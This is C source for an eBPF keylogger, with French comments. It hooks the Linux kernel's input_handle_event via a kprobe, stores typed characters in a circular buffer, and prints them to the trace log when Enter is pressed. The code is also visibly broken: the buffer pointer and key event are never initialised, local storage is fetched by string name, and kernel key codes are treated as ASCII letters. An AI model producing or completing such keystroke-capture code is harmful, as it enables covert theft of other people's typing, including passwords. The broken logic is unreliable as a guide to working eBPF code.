#include <linux/bpf.h>
#include <linux/ptrace.h>
#include <linux/input.h>
#include <linux/keyboard.h>
#include <linux/kernel.h>
#include <linux/sched.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

#include "keylogger.h"

char LICENSE[] SEC("license") = "Dual BSD/GPL";

#define MAX_MSG_SIZE 32

// Structure du tampon circulaire
struct msg_buffer {
    char msg[MAX_MSG_SIZE];  // Tableau pour stocker les caractères
    unsigned int head;       // Index de l'élément à écrire (en unsigned)
    unsigned int tail;       // Index du premier élément à lire (en unsigned)
};


// Fonction pour initialiser un tampon circulaire
void init_buffer(struct msg_buffer *msg_buf) {
    msg_buf->head = 0;
    msg_buf->tail = 0;
}

// Fonction pour ajouter un caractère dans le tampon circulaire
void add_to_buffer(struct msg_buffer *msg_buf, char key) {
    msg_buf->msg[msg_buf->head] = key;
    msg_buf->head = (msg_buf->head + 1) % MAX_MSG_SIZE;

    // Si le tampon est plein, déplace "tail" pour écraser l'élément le plus ancien
    if (msg_buf->head == msg_buf->tail) {
        msg_buf->tail = (msg_buf->tail + 1) % MAX_MSG_SIZE;
    }
}

// Fonction pour supprimer un caractère du tampon circulaire (déplacement de "tail")
void remove_from_buffer(struct msg_buffer *msg_buf) {
    if (msg_buf->tail != msg_buf->head) {  // Si le tampon n'est pas vide
        msg_buf->tail = (msg_buf->tail + 1) % MAX_MSG_SIZE;
    }
}

// Fonction pour lire le caractère à l'index "tail"
char read_from_buffer(struct msg_buffer *msg_buf, int index) {
    // si index non spécifié, on lit le caractère à l'index "tail"
    if (index == -1) {
        index = msg_buf->tail;
    }
    if (index < 0 || index >= MAX_MSG_SIZE) {
        return -1;  // Retourne -1 si l'index est invalide
    }
    if (msg_buf->tail == msg_buf->head) {
        return -1;  // Retourne -1 si le tampon est vide
    }
    return msg_buf->msg[index];  // Retourne le caractère à l'index spécifié
}

void clear_buffer(struct msg_buffer *msg_buf) {
    init_buffer(msg_buf);  // Réinitialise le tampon
}

void display_buffer(struct msg_buffer *msg_buf) {
    for (unsigned int i = msg_buf->tail; i != msg_buf->head; i = (i + 1) % MAX_MSG_SIZE) {
        bpf_trace_printk("%c", read_from_buffer(msg_buf, i));  // Affiche chaque caractère
    }

}

// Fonction qui gère les actions à effectuer en fonction de la touche capturée
void handle_key_event(struct msg_buffer *msg_buf, int key, int *capslock, int *shift) {
    // Si Capslock ou Shift est activé, on convertit la lettre en majuscule
    int is_uppercase = (*capslock || *shift);

    switch (key) {
        // Gestion des caractères alphabétiques (majuscule ou minuscule)
        case KEY_A ... KEY_Z:
            // Si Capslock ou Shift est activé, on ajoute une majuscule
            if (is_uppercase) {
                add_to_buffer(msg_buf, key);  // Ajouter directement la lettre majuscule
            } else {
                add_to_buffer(msg_buf, key + 'a' - 'A');  // Convertir en minuscule
            }
            break;

        // Gestion des chiffres et symboles spéciaux
        case KEY_1 ... KEY_9:
        case KEY_COMMA:
        case KEY_DOT:
        case KEY_MINUS:
        case KEY_EQUAL:
        case KEY_SPACE:
            add_to_buffer(msg_buf, key);
            break;

        // Gestion de la touche BACKSPACE (supprimer la dernière entrée)
        case KEY_BACKSPACE:
            remove_from_buffer(msg_buf);
            break;

        // Gestion de la touche TAB (effacer tout le tampon)
        case KEY_TAB:
            clear_buffer(msg_buf);
            break;

        // Gestion de la touche ENTER (afficher le tampon)
        case KEY_ENTER:
            // Affiche le tampon via le perf buffer (implémenté ailleurs)
            display_buffer(msg_buf);
            break;

        // Gestion de la touche CAPSLOCK (toggle majuscule/minuscule)
        case KEY_CAPSLOCK:
            *capslock = !*capslock;  // Inverser l'état de Capslock
            break;

    }
}



// Fonction qui attend l'événement de touche et appelle handle_key_event
SEC("kprobe/input_handle_event")
int wait_for_key_event(struct pt_regs *ctx) {
    struct msg_buffer *msg_buf;
    int *capslock = bpf_get_local_storage("capslock");
    int *shift = bpf_get_local_storage("shift");
    int key_event;

    // Lorsque la touche est détectée, appelez handle_key_event
    handle_key_event(msg_buf, key_event, capslock, shift);

    return 0;
}
